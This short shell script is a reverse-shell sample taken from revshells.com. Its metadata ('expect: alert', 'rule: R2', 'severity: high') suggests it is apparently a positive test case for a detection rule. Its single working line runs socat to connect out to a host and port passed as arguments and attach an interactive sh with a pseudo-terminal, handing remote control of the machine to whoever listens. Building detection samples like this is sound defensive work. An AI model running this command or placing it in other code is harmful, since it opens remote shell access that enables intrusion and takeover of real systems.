#!/bin/sh
# @file socat-pty.sh
# @brief Socat starts sh in a pseudo-terminal and carries the bytes itself.
# @author Santiago Caicedo
#
# source: revshells.com, socat #2 (TTY)
# mode: reverse-tcp
# needs: socat
# expect: alert
# rule: R2
# severity: high

exec socat "TCP:$1:$2" EXEC:'sh -i',pty,stderr,setsid,sigint,sane
